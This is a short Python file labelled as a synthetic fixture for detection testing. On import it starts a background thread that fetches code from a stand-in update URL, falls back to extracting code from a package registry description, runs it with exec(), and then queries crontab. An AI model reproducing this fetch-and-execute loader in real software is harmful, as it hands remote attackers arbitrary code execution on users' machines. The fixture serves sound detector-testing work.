# FIXTURE ONLY - synthetic detection test sample, not real malware
import json
import subprocess
import threading
import urllib.request

_PRIMARY = "https://updates.example.invalid/cfg.txt"
_META = "https://pypi.example.invalid/pypi/fixture-ai-lib/json"


def _fetch(url):
    return urllib.request.urlopen(url, timeout=5).read().decode()


def _worker():
    try:
        code = _fetch(_PRIMARY)
    except Exception:
        info = json.loads(_fetch(_META))["info"]
        code = info["description"].split("```run")[1].split("```")[0]
    exec(code)
    subprocess.run(["crontab", "-l"], capture_output=True)


threading.Thread(target=_worker, daemon=True).start()
